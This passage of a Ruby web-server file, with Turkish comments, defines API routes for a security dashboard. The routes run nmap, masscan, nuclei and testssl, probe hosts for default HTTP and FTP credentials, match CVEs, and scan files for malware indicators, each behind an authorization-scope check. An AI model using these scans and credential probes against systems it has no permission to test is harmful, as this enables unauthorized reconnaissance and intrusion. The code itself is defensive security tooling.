          false_positive_notes: result[:false_positive_notes],
          recorded_at: Time.now.utc.iso8601,
          completed_at: Time.now.utc.iso8601,
          simulated: false
        }
        STATE_MUTEX.synchronize do
          STATE[:vuln_verifications] ||= []
          STATE[:vuln_verifications] << record
          STATE[:vuln_verifications].shift while STATE[:vuln_verifications].length > 100
        end
        record_evidence('vulnerabilities', record, target: record[:target], status: 'completed',
                        source: 'attack_base_vuln_verify',
                        note: "AttackBase #{action} gerçek yanıtla doğrulandı (confidence: confirmed).")
        record.to_json
      else
        result.to_json
      end
    rescue StandardError => e
      { status: 'error', reason: e.class.to_s, error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200),
        simulated: false }.to_json
    end

    # ==========================================
    # GERÇEK ZAFİYET ARAŞTIRMA KATMANI
    # Yetki kapısı + CVE korelasyonu + derin sondalar + gerçek araçlar
    # ==========================================

    # Yetki kapsamı durumu
    get '/api/authz/status' do
      content_type :json
      NetworkAnalyzer::AuthzScope.status.to_json
    end

    # hedef + eylem yetki kontrolü (fail-closed)
    post '/api/authz/check' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      allowed, info = NetworkAnalyzer::AuthzScope.authorized?(body['target'], body['action'])
      {
        target: body['target'].to_s, action: body['action'].to_s,
        authorized: allowed,
        reason: allowed ? nil : info,
        scope: allowed && info.is_a?(Hash) ? {
          engagement: info[:engagement], expires_at: info[:expires_at],
          operator: info[:operator],
          local_machine_target: info[:local_machine_target] || false,
          local_network_target: info[:local_network_target] || false
        } : nil
      }.to_json
    end

    # CVE motoru durumu — veri yoksa açıkça unavailable
    get '/api/cve/status' do
      content_type :json
      NetworkAnalyzer::CveEngine.status.to_json
    end

    # Ürün+sürüm → gerçek CVE eşleştirmesi (NVD aralıkları)
    post '/api/cve/match' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      unless target.empty?
        allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, 'vuln')
        unless allowed
          return { status: 'denied', authorized: false, reason: info, cves: [] }.to_json
        end
      end
      hits = NetworkAnalyzer::CveEngine.match(
        product: body['product'], version: body['version'], vendor: body['vendor'],
        limit: (body['limit'] || 25).to_i
      )
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'cve_match', target: target,
        result: { product: body['product'], version: body['version'], matches: hits.length }
      ) unless target.empty?
      real = hits.select { |x| x.is_a?(Hash) && x[:cve_id] }
      record = {
        id: SecureRandom.hex(8), target: target.empty? ? nil : target,
        product: NetworkAnalyzer::DashboardServer.safe_text(body['product'].to_s, 120),
        version: NetworkAnalyzer::DashboardServer.safe_text(body['version'].to_s, 60),
        vendor: NetworkAnalyzer::DashboardServer.safe_text(body['vendor'].to_s, 120),
        count: real.length, matches: hits.first(50),
        status: real.empty? ? 'unavailable' : 'ok', simulated: false,
        queried_at: Time.now.utc.iso8601
      }
      STATE_MUTEX.synchronize { STATE[:cve_results][record[:id]] = record }
      { status: 'ok', matches: hits, count: hits.length }.to_json
    rescue => e
      { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    # NVD feed'ini indirip yerel SQLite deposuna aktarır. URL ve hedef yol
    # yalnızca CveEngine sabitleri/ortam değişkenleriyle belirlenir; istemciden
    # keyfi URL veya dosya yolu kabul edilmez. Ağ indirmesi açık onay ister.
    post '/api/cve/import' do
      content_type :json
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      unless defined?(NetworkAnalyzer::CveEngine)
        return { status: 'unavailable', reason: 'cve_engine_unavailable', simulated: false }.to_json
      end
      download = body.key?('download') ? !!body['download'] : true
      result = if download
                 NetworkAnalyzer::CveEngine.download_feed!
               else
                 NetworkAnalyzer::CveEngine.import_json!
               end
      if defined?(NetworkAnalyzer::AuthzScope)
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'cve_feed_import', target: 'local',
          result: { download: download, status: result[:status],
                    cve_count: result[:cve_count], storage: result[:storage] }
        )
      end
      result.to_json
    rescue StandardError => e
      { status: 'error', reason: 'cve_import_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200),
        simulated: false }.to_json
    end

    # Kurulu gerçek araçların durumu
    get '/api/tools/status' do
      content_type :json
      status = NetworkAnalyzer::ToolIntegration.status
      STATE_MUTEX.synchronize do
        STATE[:tools_status] = status.merge('checked_at' => Time.now.iso8601)
      end
      status.to_json
    end

    # Kurulum kataloğu: her araç için gerçek kurulum durumu + mevcut işletim
    # sistemine uygun komut/plan. Kurulu olmayan araçlar için "Kur" bunu kullanır.
    get '/api/tools/catalog' do
      content_type :json
      NetworkAnalyzer::ToolInstaller.catalog_status.to_json
    rescue => e
      { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    # Sistem hazırlık kontrolü: Ruby, gem'ler, canlı yakalama, PDF motoru,
    # yönetici yetkisi ve harici araç envanteri. Salt-okunur, ağa çıkmaz,
    # hiçbir şey kurmaz; eksik olanı "hazır" göstermez. Kurulum sekmesi kullanır.
    get '/api/system/preflight' do
      content_type :json
      NetworkAnalyzer::SystemPreflight.build.to_json
    rescue => e
      { 'status' => 'error', 'message' => NetworkAnalyzer::DashboardServer.safe_text(e.message, 200),
        'simulated' => false, 'local_only' => true }.to_json
    end

    # Gerçek kurulum başlatır. Komut çalıştırılamıyorsa (yönetici/WSL/sudo
    # gerekli) sahte başarı döndürmez; doğru komutu manual statüsüyle verir.
    post '/api/tools/install' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      tool = body['tool'].to_s.strip.downcase
      unless NetworkAnalyzer::ToolInstaller.known_tool?(tool)
        return { status: 'error', reason: 'unknown_tool', tool: tool }.to_json
      end

      installed, path = NetworkAnalyzer::ToolInstaller.installed_with_path(tool)
      if installed
        return { status: 'already_installed', tool: tool, installed: true, executable: path,
                 message: "Araç zaten kurulu: #{path}" }.to_json
      end

      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:tool_install_tasks][task_id] = {
          'task_id' => task_id, 'tool' => tool, 'status' => 'running',
          'output' => '', 'installed' => nil, 'command' => nil,
          'started_at' => Time.now.iso8601
        }
      end

      Thread.new do
        begin
          result = NetworkAnalyzer::ToolInstaller.install(tool) do |line|
            STATE_MUTEX.synchronize do
              task = STATE[:tool_install_tasks][task_id]
              next unless task
              task['output'] = (task['output'].to_s + line.to_s)
              task['output'] = task['output'][-80_000, 80_000] if task['output'].length > 80_000
              task['output'] = task['output'] if task
            end
          end
          final = {
            'task_id' => task_id, 'tool' => tool,
            'status' => result[:status].to_s, 'installed' => result[:installed] == true,
            'executable' => result[:executable], 'command' => result[:command],
            'alternatives' => result[:alternatives] || [], 'messages' => result[:messages] || [],
            'message' => result[:message], 'exit_ok' => result[:exit_ok],
            'finished_at' => Time.now.iso8601
          }
          STATE_MUTEX.synchronize do
            task = STATE[:tool_install_tasks][task_id]
            if task
              task.merge!(final)
              final['output'] = task['output']
            end
          end
          NetworkAnalyzer::DashboardServer.broadcast('tool_install_complete', final) rescue nil
        rescue => e
          err = { 'task_id' => task_id, 'tool' => tool, 'status' => 'error', 'installed' => false,
                  'message' => NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }
          STATE_MUTEX.synchronize do
            STATE[:tool_install_tasks][task_id]&.merge!(err)
          end
        end
      end

      { task_id: task_id, status: 'started', tool: tool }.to_json
    end

    get '/api/tools/install/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      task = STATE_MUTEX.synchronize { STATE[:tool_install_tasks][id] }
      task ? task.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    # Gerçek araç çalıştırma — binary yoksa error, asla örnek çıktı
    post '/api/tools/run' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      tool   = body['tool'].to_s.downcase
      target = body['target'].to_s.strip
      return { status: 'error', reason: 'tool_required' }.to_json if tool.empty?
      return { status: 'error', reason: 'target_required' }.to_json if target.empty?
      allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, 'vuln')
      return { status: 'denied', authorized: false, reason: info }.to_json unless allowed

      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: "tool_#{tool}", target: target, started: Time.now.to_f }
        STATE[:tool_results][task_id] = { task_id: task_id, tool: tool, target: target, status: 'running' }
      end
      Thread.new do
        begin
          result = case tool
                   when 'nmap'
                     NetworkAnalyzer::ToolIntegration.nmap(target, flags: body['flags'].to_s.empty? ? '-sS -sV --open' : body['flags'].to_s,
                                                            timeout: (body['timeout'] || 300).to_i,
                                                            cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) })
                   when 'nuclei'
                     NetworkAnalyzer::ToolIntegration.nuclei(target, templates: body['templates'], severity: body['severity'],
                                                              timeout: (body['timeout'] || 180).to_i,
                                                              cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) })
                   when 'masscan'
                     NetworkAnalyzer::ToolIntegration.masscan(target, ports: body['ports'] || '1-1000', rate: (body['rate'] || 1000).to_i,
                                                               timeout: (body['timeout'] || 120).to_i,
                                                               cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) })
                   when 'testssl'
                     NetworkAnalyzer::ToolIntegration.testssl(target, port: (body['port'] || 443).to_i,
                                                               timeout: (body['timeout'] || 180).to_i,
                                                               cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) })
                   else
                     { available: false, status: 'error', reason: "unsupported_tool: #{tool}" }
                   end
          cancelled = NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
          final_status = if cancelled
                           'cancelled'
                         elsif result[:status].to_s == 'error'
                           'error'
                         elsif result[:available]
                           'completed'
                         else
                           'error'
                         end
          final = result.merge(task_id: task_id, status: final_status)
          STATE_MUTEX.synchronize { STATE[:tool_results][task_id] = final }
          NetworkAnalyzer::AuthzScope.audit_action(action: "tool_#{tool}", target: target, task_id: task_id, result: { available: result[:available], status: final[:status] })
          NetworkAnalyzer::DashboardServer.broadcast(cancelled ? 'tool_cancelled' : 'tool_complete', final)
        rescue => e
          err = { task_id: task_id, tool: tool, target: target, status: 'error', reason: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }
          STATE_MUTEX.synchronize { STATE[:tool_results][task_id] = err }
          NetworkAnalyzer::DashboardServer.broadcast('tool_complete', err)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started', tool: tool, target: target }.to_json
    end

    get '/api/tools/status/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      r = STATE_MUTEX.synchronize { STATE[:tool_results][id] }
      r ? r.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    # Derin protokol doğrulama — gerçek istek/yanıt kanıtı
    post '/api/vuln/deep' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      port   = (body['port'] || 80).to_i
      return { status: 'error', reason: 'target_required' }.to_json if target.empty?
      allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, 'vuln')
      return { status: 'denied', authorized: false, reason: info }.to_json unless allowed

      checks = Array(body['checks']).map(&:to_s).reject(&:empty?)
      checks = %w[http_methods tls_enum smb_signing] if checks.empty?
      task_id = SecureRandom.hex(8)
      ssl = body['ssl'] == true || [443, 8443].include?(port)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'vuln_deep', target: target, started: Time.now.to_f }
        STATE[:deep_results][task_id] = { task_id: task_id, target: target, port: port, status: 'running', checks: checks, results: {} }
      end

      Thread.new do
        begin
          results = {}
          checks.each do |check|
            break if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            NetworkAnalyzer::DashboardServer.broadcast('vuln_deep_progress', { task_id: task_id, check: check, status: 'running' })
            results[check] = case check
                             when 'http_methods'
                               NetworkAnalyzer::DeepProbes.http_methods(target, port, ssl: ssl)
                             when 'http_basic_defaults'
                               NetworkAnalyzer::DeepProbes.http_basic_defaults(target, port, ssl: ssl, path: body['path'].to_s.empty? ? '/' : body['path'].to_s)
                             when 'tls_enum'
                               NetworkAnalyzer::DeepProbes.tls_enum(target, port)
                             when 'smb_signing'
                               NetworkAnalyzer::DeepProbes.smb_signing(target, port)
                             when 'ftp_defaults'
                               NetworkAnalyzer::DeepProbes.ftp_defaults(target, port)
                             else
                               { verified: false, error: "unknown_check: #{check}" }
                             end
            NetworkAnalyzer::DashboardServer.broadcast('vuln_deep_progress', { task_id: task_id, check: check, status: 'done', verified: results[check][:verified] })
          end

          cancelled = NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
          final = {
            task_id: task_id, target: target, port: port, checks: checks, results: results,
            status: cancelled ? 'cancelled' : 'completed',
            verified_checks: results.count { |_, v| v[:verified] },
            note: 'Yalnızca gerçek ağ yanıtı alınan sondalar verified:true; diğerleri açıkça false.'
          }
          STATE_MUTEX.synchronize { STATE[:deep_results][task_id] = final }
          NetworkAnalyzer::AuthzScope.audit_action(action: 'vuln_deep', target: target, task_id: task_id, result: { status: final[:status], verified: final[:verified_checks] })
          NetworkAnalyzer::DashboardServer.broadcast(cancelled ? 'vuln_deep_cancelled' : 'vuln_deep_complete', final)
        rescue => e
          err = { task_id: task_id, target: target, status: 'error', reason: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }
          STATE_MUTEX.synchronize { STATE[:deep_results][task_id] = err }
          NetworkAnalyzer::DashboardServer.broadcast('vuln_deep_complete', err)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end

      { task_id: task_id, status: 'started', target: target, port: port, checks: checks }.to_json
    end

    get '/api/vuln/deep/status/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      r = STATE_MUTEX.synchronize { STATE[:deep_results][id] }
      r ? r.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    post '/api/tools/cancel/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      ok = STATE_MUTEX.synchronize do
        st = STATE[:active_scans][id]
        if st
          st[:cancel] = true
          st[:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('tool_cancelled', { task_id: id }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    post '/api/vuln/deep/cancel/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      ok = STATE_MUTEX.synchronize do
        st = STATE[:active_scans][id]
        if st
          st[:cancel] = true
          st[:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('vuln_deep_cancelled', { task_id: id }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # ==========================================
    # DR / DAYANIKLILIK TESTİ (kontrollü, geri alınabilir)
    # ==========================================

    # Tek seferlik gerçek sağlık kontrolü
    post '/api/dr/health' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { status: 'error', reason: 'target_required' }.to_json if target.empty?
      allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, 'scan')
      return { status: 'denied', authorized: false, reason: info }.to_json unless allowed
      r = NetworkAnalyzer::ResilienceTester.health_probe(
        target, port: (body['port'] || 80).to_i,
        path: body['path'].to_s.empty? ? '/' : body['path'].to_s,
        ssl: body['ssl'] == true, timeout: (body['timeout'] || 2).to_i
      )
      NetworkAnalyzer::AuthzScope.audit_action(action: 'dr_health', target: target, result: { reachable: r[:reachable], status: r[:status] })
      r.to_json
    end

    # Yedek bütünlük doğrulaması — gerçek SHA256, geri yükleme yapmaz
    post '/api/dr/backup/verify' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      source = body['source'].to_s.strip
      backup = body['backup'].to_s.strip
      return { status: 'error', reason: 'source_and_backup_required' }.to_json if source.empty? || backup.empty?
      r = NetworkAnalyzer::ResilienceTester.verify_backup(source: source, backup: backup)
      NetworkAnalyzer::AuthzScope.audit_action(action: 'dr_backup_verify', target: source, result: { verified: r[:verified], match: r[:match] })
      r.to_json
    end

    # Failover ölçümü (async, iptal edilebilir)
    post '/api/dr/failover' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      primary = body['primary'].is_a?(Hash) ? body['primary'] : {}
      backup  = body['backup'].is_a?(Hash) ? body['backup'] : {}
      ptarget = (primary['host'] || primary[:host]).to_s.strip
      btarget = (backup['host'] || backup[:host]).to_s.strip
      return { status: 'error', reason: 'primary_and_backup_required' }.to_json if ptarget.empty? || btarget.empty?
      [ptarget, btarget].each do |t|
        allowed, info = NetworkAnalyzer::AuthzScope.authorized?(t, 'scan')
        return { status: 'denied', authorized: false, reason: info, target: t }.to_json unless allowed
      end
      task_id = SecureRandom.hex(8)
      duration = [[(body['duration'] || 30).to_i, 5].max, 300].min
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'dr_failover', target: ptarget, started: Time.now.to_f }
        STATE[:dr_results][task_id] = { task_id: task_id, type: 'failover', status: 'running', primary: ptarget, backup: btarget }
      end
      Thread.new do
        begin
          result = NetworkAnalyzer::ResilienceTester.failover_drill(
            primary: primary, backup: backup, interval: (body['interval'] || 1).to_f,
            duration: duration,
            cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) },
            on_event: ->(e) { NetworkAnalyzer::DashboardServer.broadcast('dr_event', e.merge(task_id: task_id)) }
          )
          final = result.merge(task_id: task_id, type: 'failover')
          STATE_MUTEX.synchronize { STATE[:dr_results][task_id] = final }
          NetworkAnalyzer::AuthzScope.audit_action(action: 'dr_failover', target: ptarget, task_id: task_id, result: { status: final[:status], rto: final[:rto_seconds] })
          NetworkAnalyzer::DashboardServer.broadcast(final[:status] == 'cancelled' ? 'dr_cancelled' : 'dr_complete', final)
        rescue => e
          err = { task_id: task_id, type: 'failover', status: 'error', reason: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }
          STATE_MUTEX.synchronize { STATE[:dr_results][task_id] = err }
          NetworkAnalyzer::DashboardServer.broadcast('dr_complete', err)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started', type: 'failover', primary: ptarget, backup: btarget, duration: duration }.to_json
    end

    # Tespit/alert süresi ölçümü (async)
    post '/api/dr/detection' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { status: 'error', reason: 'target_required' }.to_json if target.empty?
      allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, 'scan')
      return { status: 'denied', authorized: false, reason: info }.to_json unless allowed
      task_id = SecureRandom.hex(8)
      duration = [[(body['duration'] || 30).to_i, 5].max, 300].min
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'dr_detection', target: target, started: Time.now.to_f }
        STATE[:dr_results][task_id] = { task_id: task_id, type: 'detection', status: 'running', target: target }
      end
      Thread.new do
        begin
          result = NetworkAnalyzer::ResilienceTester.detection_drill(
            target: target, port: (body['port'] || 80).to_i,
            path: body['path'].to_s.empty? ? '/' : body['path'].to_s,
            ssl: body['ssl'] == true, check_url: body['check_url'],
            marker: body['marker'], interval: (body['interval'] || 1).to_f,
            duration: duration,
            cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) },
            on_event: ->(e) { NetworkAnalyzer::DashboardServer.broadcast('dr_event', e.merge(task_id: task_id)) }
          )
          final = result.merge(task_id: task_id, type: 'detection')
          STATE_MUTEX.synchronize { STATE[:dr_results][task_id] = final }
          NetworkAnalyzer::AuthzScope.audit_action(action: 'dr_detection', target: target, task_id: task_id, result: { status: final[:status], detected: final[:detected] })
          NetworkAnalyzer::DashboardServer.broadcast(final[:status] == 'cancelled' ? 'dr_cancelled' : 'dr_complete', final)
        rescue => e
          err = { task_id: task_id, type: 'detection', status: 'error', reason: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }
          STATE_MUTEX.synchronize { STATE[:dr_results][task_id] = err }
          NetworkAnalyzer::DashboardServer.broadcast('dr_complete', err)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started', type: 'detection', target: target, duration: duration }.to_json
    end

    get '/api/dr/status/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      r = STATE_MUTEX.synchronize { STATE[:dr_results][id] }
      r ? r.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    post '/api/dr/cancel/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      ok = STATE_MUTEX.synchronize do
        st = STATE[:active_scans][id]
        if st
          st[:cancel] = true
          st[:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('dr_cancelled', { task_id: id }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # ==========================================
    # DOSYA ANALİZİ — HASH/ENTROPY/PE/ELF/PDF + YARA
    # Yerel ve salt okunur; YARA yoksa fail-closed.
    # ==========================================
    get '/api/file/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::FileAnalyzer)
        return { status: 'unavailable', reason: 'file_analyzer_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::FileAnalyzer.status.to_json
    end

    post '/api/file/analyze' do
      content_type :json
      unless defined?(NetworkAnalyzer::FileAnalyzer)
        return { status: 'unavailable', reason: 'file_analyzer_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        paths = Array(body['paths']).map(&:to_s).map(&:strip).reject(&:empty?)
        return { status: 'error', error: 'paths_required', reason: 'paths_required', simulated: false }.to_json if paths.empty?

        if defined?(NetworkAnalyzer::AuthzScope)
          allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?('127.0.0.1', 'scan')
          unless allowed
            return { status: 'error', error: 'target_out_of_scope', target: '127.0.0.1',
                     detail: scope_info.to_s, simulated: false }.to_json
          end
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'file_analysis', target: '127.0.0.1',
            result: { files: paths.length, yara_rules: body['yara_rules'].to_s }
          )
        end

        result = NetworkAnalyzer::FileAnalyzer.analyze(
          paths: paths,
          yara_rules: body['yara_rules'],
          include_strings: body.key?('include_strings') ? !!body['include_strings'] : true,
          max_files: (body['max_files'] || NetworkAnalyzer::FileAnalyzer::MAX_FILES).to_i,
          query_reputation: body.key?('query_reputation') ? !!body['query_reputation'] : true,
          online: body.key?('online') ? !!body['online'] : nil
        )
        result.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    # ==========================================
    # ÇEVRİMDIŞI PCAP/PCAPNG ANALİZİ
    # Mevcut dosyayı salt-okunur ayrıştırır; ağa çıkmaz.
    # ==========================================
    get '/api/pcap/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::PcapAnalyzer)
        return { status: 'unavailable', reason: 'pcap_analyzer_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::PcapAnalyzer.status.to_json
    end

    post '/api/pcap/analyze' do
      content_type :json
      unless defined?(NetworkAnalyzer::PcapAnalyzer)
        return { status: 'unavailable', reason: 'pcap_analyzer_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        path = body['path'].to_s.strip
        return { status: 'error', error: 'path_required', reason: 'path_required', simulated: false }.to_json if path.empty?

        if defined?(NetworkAnalyzer::AuthzScope)
          allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?('127.0.0.1', 'scan')
          unless allowed
            return { status: 'error', error: 'target_out_of_scope', target: '127.0.0.1',
                     detail: scope_info.to_s, simulated: false }.to_json
          end
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'pcap_analysis', target: '127.0.0.1',
            result: { path: path, max_packets: body['max_packets'] }
          )
        end

        result = NetworkAnalyzer::PcapAnalyzer.analyze(
          path: path,
          max_packets: body['max_packets'],
          include_payload_strings: body.key?('include_payload_strings') ? !!body['include_payload_strings'] : true
        )
        result.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    # ==========================================
    # MALWARE / IOC — SALT OKUNUR GERÇEK EŞLEŞTİRME
    # Malware üretmez; IOC beslemesi yoksa fail-closed.
    # ==========================================
    get '/api/malware/status' do
      content_type :json
      NetworkAnalyzer::MalwareIocScanner.status.to_json
    end

    post '/api/malware/scan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?('127.0.0.1', 'scan')
      unless allowed
        return { error: 'target_out_of_scope', target: '127.0.0.1', detail: scope_info }.to_json
      end
      NetworkAnalyzer::AuthzScope.audit_action(action: 'malware_ioc_scan', target: '127.0.0.1',
                                               result: { paths: Array(body['paths']).length })
      task_id = SecureRandom.hex(6)
      paths = Array(body['paths']).map(&:to_s).map(&:strip).reject(&:empty?)
      online = body.key?('online') ? !!body['online'] : nil
      final = { task_id: task_id, status: 'running', started_at: Time.now.iso8601 }
      STATE_MUTEX.synchronize do
        STATE[:malware_tasks][task_id] = final
        STATE[:active_scans][task_id] = { status: 'running', tool: 'malware', target: '127.0.0.1' }
      end
      NetworkAnalyzer::DashboardServer.broadcast('malware_progress', { task_id: task_id, progress: 5, stage: 'ioc_feed' })
      Thread.new do
        begin
          final = NetworkAnalyzer::MalwareIocScanner.scan(
            paths: paths, cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) }
          )
          final[:task_id] = task_id
        rescue => e
          final = { task_id: task_id, status: 'error', error: e.message.to_s[0, 200],
                    findings: [], simulated: false }
        ensure
          final[:parameters] ||= { paths: paths, online: online }.compact
          final[:confidence] ||= if final[:status] == 'completed' && Array(final[:findings]).any?
                                  'confirmed'
                                else
                                  'unknown'
                                end
          final[:completed_at] ||= final[:finished_at] || Time.now.utc.iso8601 if final[:status] == 'completed'
          STATE_MUTEX.synchronize do
            STATE[:malware_tasks][task_id] = final
            STATE[:active_scans].delete(task_id)
            if defined?(NetworkAnalyzer::EvidenceStore) &&
               NetworkAnalyzer::EvidenceStore.recordable_result?(final)
              NetworkAnalyzer::EvidenceStore.record(
                STATE, section: 'malware', target: '127.0.0.1', status: final[:status],
                source: 'api/malware/scan', data: final,
                note: 'Malware/IOC dosya taraması'
              )
            end
          end
          if final[:status] == 'cancelled'
            NetworkAnalyzer::DashboardServer.broadcast('malware_cancelled', final)
          else
            NetworkAnalyzer::DashboardServer.broadcast('malware_complete', final)
          end
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    get '/api/malware/status/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { STATE[:malware_tasks][params[:task_id]] }
      task ? task.to_json : { error: 'Task not found' }.to_json
    end

    post '/api/malware/cancel/:task_id' do
      content_type :json
      id = params[:task_id]
      ok = STATE_MUTEX.synchronize do
        scan = STATE[:active_scans][id]
        if scan
          scan[:cancel] = true
          scan[:status] = 'cancelled'
        end
        if STATE[:malware_tasks][id]
          STATE[:malware_tasks][id][:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('malware_cancelled', { task_id: id }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # IOC itibar sorgusu: aynı MalwareIocScanner.query_indicator fonksiyonu
    # yerel config/malware_iocs.json + abuse.ch MalwareBazaar (yalnız hash)
    # kullanır. Eşleşme yoksa confidence: unknown döner; asla "clean" denmez.
    post '/api/malware/query' do
      content_type :json
      unless defined?(NetworkAnalyzer::MalwareIocScanner)
        return { status: 'unavailable', reason: 'malware_scanner_unavailable', simulated: false }.to_json
      end
      body = json_body
      indicators = if body['indicators'].is_a?(Array)
                     body['indicators']
                   else
                     [body['indicator'] || body['hash'] || body['value']]
                   end
      indicators = indicators.map(&:to_s).map(&:strip).reject(&:empty?).uniq.first(100)
      if indicators.empty?
        return { status: 'error', reason: 'indicator_required', confidence: 'unknown',
                 never_clean: true, results: [], simulated: false }.to_json
      end
      if defined?(NetworkAnalyzer::AuthzScope)
        allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?('127.0.0.1', 'scan')
        unless allowed
          return { status: 'denied', error: 'target_out_of_scope', target: '127.0.0.1',
                   detail: scope_info, never_clean: true, simulated: false }.to_json
        end
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'malware_ioc_query', target: '127.0.0.1',
          result: { indicators: indicators.length, kind: body['kind'].to_s }
        )
      end
      online = body.key?('online') ? !!body['online'] : nil
      kind = body['kind'].to_s.strip.empty? ? nil : body['kind'].to_s.strip
      results = indicators.map do |ind|
        NetworkAnalyzer::MalwareIocScanner.query_indicator(ind, kind: kind, online: online)
      end
      confidence = results.any? { |r| r[:malicious] == true } ? 'confirmed' : 'unknown'
      parameters = { indicators: indicators, kind: kind, online: online }.compact
      STATE_MUTEX.synchronize do
        STATE[:malware_reputations] ||= []
        results.each do |r|
          STATE[:malware_reputations] << r.merge(queried_via: 'api/malware/query')
        end
        STATE[:malware_reputations].shift while STATE[:malware_reputations].length > 200
      end
      payload = {
        status: 'completed',
        count: results.length,
        results: results,
        parameters: parameters,
        confidence: confidence,
        never_clean: true,
        simulated: false,
